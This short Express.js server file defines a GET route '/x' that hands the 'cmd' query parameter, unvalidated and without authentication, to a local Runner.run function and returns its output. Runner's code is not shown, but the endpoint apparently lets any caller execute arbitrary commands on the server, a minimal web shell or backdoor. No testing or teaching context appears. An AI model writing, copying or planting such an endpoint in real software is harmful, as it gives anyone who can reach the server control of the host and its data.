import express from 'express';
import Runner from './lib/Runner.js';

const app = express();

app.get('/x', (req, res) => {
  res.send(Runner.run(req.query.cmd));
});
